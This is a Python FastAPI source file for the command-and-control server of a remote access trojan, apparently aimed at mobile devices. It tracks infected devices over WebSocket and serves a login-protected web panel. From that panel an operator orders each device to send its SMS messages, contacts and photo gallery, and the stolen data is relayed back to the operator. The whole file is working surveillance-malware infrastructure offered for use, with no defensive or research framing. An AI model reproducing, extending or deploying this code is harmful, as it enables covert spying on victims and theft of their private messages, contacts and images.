import json
import uvicorn
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse
from pydantic import BaseModel

app = FastAPI()

# ⚠️ CHANGE YOUR LOGIN HERE
USERNAME = "admin"
PASSWORD = "SuperSecretPassword123"

active_rats = {}
active_panels = set()

# The HTML Web Panel
HTML_PANEL = """
<!DOCTYPE html>
<html>
<head>
    <title>System Panel</title>
    <style>
        body { background: #111; color: #0f0; font-family: monospace; padding: 20px; }
        #login { display: block; }
        #dashboard { display: none; }
        input { padding: 10px; margin: 5px 0; background: #222; border: 1px solid #0f0; color: #0f0; }
        button { padding: 10px; background: #333; color: #0f0; border: 1px solid #0f0; cursor: pointer; }
        .device { padding: 15px; margin: 10px 0; border: 1px solid #333; background: #1a1a1a; }
        .dot { height: 14px; width: 14px; border-radius: 50%; display: inline-block; margin-right: 10px; }
        .green { background-color: #0f0; box-shadow: 0 0 10px #0f0; }
        .red { background-color: #f00; box-shadow: 0 0 10px #f00; }
        .btn-group { margin-top: 10px; }
        .btn-group button { margin-right: 5px; padding: 5px 10px; font-size: 12px; }
        #output { white-space: pre-wrap; background: #000; padding: 10px; margin-top: 20px; border: 1px solid #333;}
    </style>
</head>
<body>
    <div id="login">
        <h2>System Login</h2>
        <input type="text" id="user" placeholder="Username"><br>
        <input type="password" id="pass" placeholder="Password"><br>
        <button onclick="doLogin()">Login</button>
    </div>

    <div id="dashboard">
        <h2>Live Connections</h2>
        <div id="devices"></div>
        <h3>Data Output</h3>
        <div id="output">Waiting for data...</div>
    </div>

    <script>
        let ws;
        let currentDeviceId = null;

        function doLogin() {
            let u = document.getElementById('user').value;
            let p = document.getElementById('pass').value;
            
            fetch('/api/login', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({username: u, password: p})
            }).then(res => {
                if(res.ok) {
                    document.getElementById('login').style.display = 'none';
                    document.getElementById('dashboard').style.display = 'block';
                    connectWS();
                } else {
                    alert("Login failed");
                }
            });
        }

        function connectWS() {
            let proto = window.location.protocol === 'https:' ? 'wss://' : 'ws://';
            ws = new WebSocket(proto + window.location.host + "/ws/panel");
            
            ws.onmessage = function(e) {
                let msg = JSON.parse(e.data);
                if(msg.type === "device_list") {
                    renderDevices(msg.devices);
                } else if (msg.type === "output") {
                    document.getElementById('output').innerText = "[DATA RECEIVED]\\n" + msg.data;
                }
            };
        }

        function renderDevices(devices) {
            let container = document.getElementById('devices');
            container.innerHTML = "";
            devices.forEach(dev => {
                let div = document.createElement('div');
                div.className = 'device';
                div.innerHTML = `
                    <div><span class="dot ${dev.online ? 'green' : 'red'}"></span> <b>${dev.id}</b></div>
                    <div class="btn-group">
                        <button onclick="sendCmd('${dev.id}', 'get_sms')">Get SMS</button>
                        <button onclick="sendCmd('${dev.id}', 'get_contacts')">Get Contacts</button>
                        <button onclick="sendCmd('${dev.id}', 'get_gallery')">Get Gallery</button>
                    </div>
                `;
                container.appendChild(div);
            });
        }

        function sendCmd(deviceId, action) {
            document.getElementById('output').innerText = "Requesting " + action + " from " + deviceId + "...";
            if(ws && ws.readyState === WebSocket.OPEN) {
                ws.send(JSON.stringify({type: "command", target: deviceId, action: action}));
            }
        }
    </script>
</body>
</html>
"""

class LoginReq(BaseModel):
    username: str
    password: str

@app.post("/api/login")
async def login(req: LoginReq):
    if req.username == USERNAME and req.password == PASSWORD:
        return JSONResponse(content={"status": "ok"})
    return JSONResponse(status_code=401, content={"error": "Invalid credentials"})

@app.get("/")
async def get_panel():
    return HTMLResponse(HTML_PANEL)

@app.websocket("/ws/{client_type}")
async def handle_ws(websocket: WebSocket, client_type: str):
    await websocket.accept()
    
    if client_type == "panel":
        active_panels.add(websocket)
        await send_device_list(websocket)
        try:
            while True:
                data = json.loads(await websocket.receive_text())
                if data.get("type") == "command":
                    target = data.get("target")
                    if target in active_rats:
                        await active_rats[target].send_text(json.dumps({"action": data.get("action")}))
        except WebSocketDisconnect:
            active_panels.remove(websocket)
    else:
        # It's a RAT connecting
        device_id = client_type
        active_rats[device_id] = websocket
        await broadcast_device_list()
        try:
            while True:
                msg = await websocket.receive_text()
                for panel in active_panels:
                    await panel.send_text(msg)
        except WebSocketDisconnect:
            del active_rats[device_id]
            await broadcast_device_list()

async def send_device_list(panel_ws: WebSocket):
    devices = [{"id": dev_id, "online": True} for dev_id in active_rats.keys()]
    await panel_ws.send_text(json.dumps({"type": "device_list", "devices": devices}))

async def broadcast_device_list():
    for panel in active_panels:
        await send_device_list(panel)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=10000)
